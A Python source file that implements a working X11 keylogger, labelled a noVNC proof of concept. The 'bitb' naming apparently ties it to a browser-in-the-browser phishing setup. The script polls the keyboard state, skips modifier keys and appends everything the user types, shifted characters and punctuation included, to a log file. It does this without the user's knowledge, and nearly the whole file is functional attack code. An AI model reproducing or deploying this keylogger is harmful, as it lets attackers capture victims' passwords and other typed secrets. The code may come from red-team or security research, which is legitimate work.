#!/usr/bin/env python3
"""
Minimal X11 keylogger for noVNC PoC.
Logs keys as the user entered them (no timestamps) to the given file (append).
Uses XQueryKeymap polling (no RECORD extension; works with TigerVNC).
"""

import os
import signal
import sys
import time

from Xlib import X, XK, display

# Modifier-only keys we skip (don't log)
SKIP_KEYS = frozenset({
    "Shift_L", "Shift_R", "Control_L", "Control_R",
    "Alt_L", "Alt_R", "Super_L", "Super_R", "Meta_L", "Meta_R",
    "ISO_Level3_Shift", "Menu",
})

# Keysym name -> display name for special keys
DISPLAY_NAMES = {
    "Return": "Enter",
    "BackSpace": "Backspace",
    "Tab": "Tab",
    "Escape": "Escape",
    "space": " ",
}

# What to write to the log stream for each key (empty string = skip)
STREAM_WRITE = {
    "Enter": "\n",
    "Tab": "\t",
    " ": " ",
    "Backspace": "",  # skip (no undo in log)
    "Escape": "",
    "period": ".",
    "comma": ",",
    "minus": "-",
    "plus": "+",
    "slash": "/",
    "backslash": "\\",
    "equal": "=",
    "bracketleft": "[",
    "bracketright": "]",
    "semicolon": ";",
    "apostrophe": "'",
    "grave": "`",
    "numbersign": "#",
    "asterisk": "*",
    "parenleft": "(",
    "parenright": ")",
    "colon": ":",
    "exclam": "!",
    "at": "@",
    "dollar": "$",
    "percent": "%",
    "asciicircum": "^",
    "ampersand": "&",
    "underscore": "_",
    "quotedbl": '"',
    "less": "<",
    "greater": ">",
    "question": "?",
}

XKBD_SIZE = 32 * 8  # 256 bits
DELAY_S = 0.01
# Skip logging for the first N polls so initial keymap state doesn't produce a phantom key
WARMUP_ITERS = 3


def getbit(keymap, idx):
    """Keymap is list of 32 ints; idx 0..255."""
    if idx >= XKBD_SIZE:
        return 0
    return (keymap[idx // 8] >> (idx % 8)) & 1


def has_shift(keymap, modmap):
    """modmap[0] = list of keycodes for Shift."""
    for kc in modmap[0]:
        if kc and getbit(keymap, kc):
            return True
    return False


def keysym_to_name(display_obj, keysym):
    """Convert keysym to string name via XK reverse lookup."""
    if not keysym:
        return ""
    for name in dir(XK):
        if name.startswith("XK_") and getattr(XK, name) == keysym:
            return name[3:]  # strip "XK_"
    return ""


def key_display_name(name):
    """Map keysym name to short display name; return '' for keys to skip."""
    if not name or name in SKIP_KEYS:
        return ""
    return DISPLAY_NAMES.get(name, name if len(name) == 1 else name)


def key_to_stream(disp):
    """What to append to the log for this key (exactly as user entered). Empty = skip."""
    if disp in STREAM_WRITE:
        return STREAM_WRITE[disp]
    if len(disp) == 1:
        return disp
    return ""


def main():
    logpath = os.environ.get("BITB_KEYLOG_PATH", "/opt/bitb-keylogs/keylog.txt")
    display_str = os.environ.get("DISPLAY", ":0")
    if len(sys.argv) >= 2:
        logpath = sys.argv[1]

    try:
        dpy = display.Display(display_str)
    except Exception as e:
        print(f"bitb-keylogger: cannot open display {display_str}: {e}", file=sys.stderr)
        return 1

    try:
        logfile = open(logpath, "a", encoding="utf-8")
    except OSError as e:
        print(f"bitb-keylogger: cannot open {logpath}: {e}", file=sys.stderr)
        return 1

    running = [True]

    def signal_handler(signum, frame):
        running[0] = False

    signal.signal(signal.SIGTERM, signal_handler)
    signal.signal(signal.SIGINT, signal_handler)

    modmap = dpy.get_modifier_mapping()
    prev = dpy.query_keymap()
    n_iter = 0

    while running[0]:
        time.sleep(DELAY_S)
        curr = dpy.query_keymap()
        for i in range(XKBD_SIZE):
            if getbit(curr, i) and not getbit(prev, i):
                column = 1 if has_shift(curr, modmap) else 0
                keysym = dpy.keycode_to_keysym(i, column)
                if not keysym:
                    continue
                name = keysym_to_name(dpy, keysym)
                disp = key_display_name(name)
                if not disp:
                    continue
                to_write = key_to_stream(disp)
                if not to_write:
                    continue
                if n_iter < WARMUP_ITERS:
                    continue  # avoid phantom key from first keymap reads
                try:
                    logfile.write(to_write)
                    logfile.flush()
                except OSError:
                    pass
        prev = curr
        n_iter += 1

    logfile.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
